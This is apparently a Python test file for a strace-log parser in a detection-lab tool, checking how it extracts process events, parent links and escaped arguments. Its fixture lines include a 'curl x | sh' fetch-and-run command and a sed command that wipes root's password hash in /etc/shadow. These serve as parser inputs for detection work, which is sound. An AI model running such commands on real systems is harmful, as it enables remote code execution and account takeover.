import unittest

from detlab import strace

INTERLEAVED = r'''100 execve("/bin/sh", ["sh", "-c", "curl x | sh"], 0x1 /* 3 vars */) = 0
100 clone(child_stack=NULL, flags=CLONE_CHILD_SETTID|SIGCHLD <unfinished ...>
101 execve("/usr/bin/curl", ["curl", "x"], 0x2 /* 3 vars */ <unfinished ...>
100 <... clone resumed>, child_tidptr=0x7f) = 101
101 <... execve resumed>) = 0
100 vfork() = 102
102 execve("/bin/sh", ["sh"], 0x3 /* 3 vars */) = 0
103 execve("/nope", ["nope"], 0x4 /* 1 var */) = -1 ENOENT (No such file or directory)
[pid   104] execve("/bin/echo", ["echo", "tab\there", "q\"uote", "\303\274"], 0x5 /* 1 var */) = 0
'''


class StraceTest(unittest.TestCase):
    def setUp(self):
        self.evs = strace.parse(INTERLEAVED)

    def test_resumed_calls_and_failures(self):
        self.assertEqual([e["Image"] for e in self.evs], ["/bin/sh", "/usr/bin/curl", "/bin/sh", "/bin/echo"])

    def test_parent_from_clone_and_vfork(self):
        curl, child_sh = self.evs[1], self.evs[2]
        self.assertEqual(curl["ParentImage"], "/bin/sh")
        self.assertEqual(curl["ParentCommandLine"], "sh -c curl x | sh")
        self.assertEqual(child_sh["ppid"], 100)

    def test_unescape(self):
        argv = self.evs[3]["argv"]
        self.assertEqual(argv[1], "tab\there")
        self.assertEqual(argv[2], 'q"uote')
        self.assertEqual(argv[3].encode("latin-1").decode("utf-8"), "ü")


if __name__ == "__main__":
    unittest.main()


class BracketInArgument(unittest.TestCase):
    def test_bracket_inside_argument_keeps_full_argv(self):
        line = '1  execve("/bin/sed", ["sed", "-i", "s/^root:[^:]*:/root::/", "/etc/shadow"], 0x7ffd /* 5 vars */) = 0\n'
        ev = strace.parse(line)[0]
        self.assertEqual(ev["argv"], ["sed", "-i", "s/^root:[^:]*:/root::/", "/etc/shadow"])
        self.assertEqual(ev["CommandLine"], "sed -i s/^root:[^:]*:/root::/ /etc/shadow")

    def test_truncated_argv_list(self):
        line = '1  execve("/bin/echo", ["echo", "a"...], 0x7ffd /* 5 vars */) = 0\n'
        self.assertEqual(strace.parse(line)[0]["argv"], ["echo", "a"])
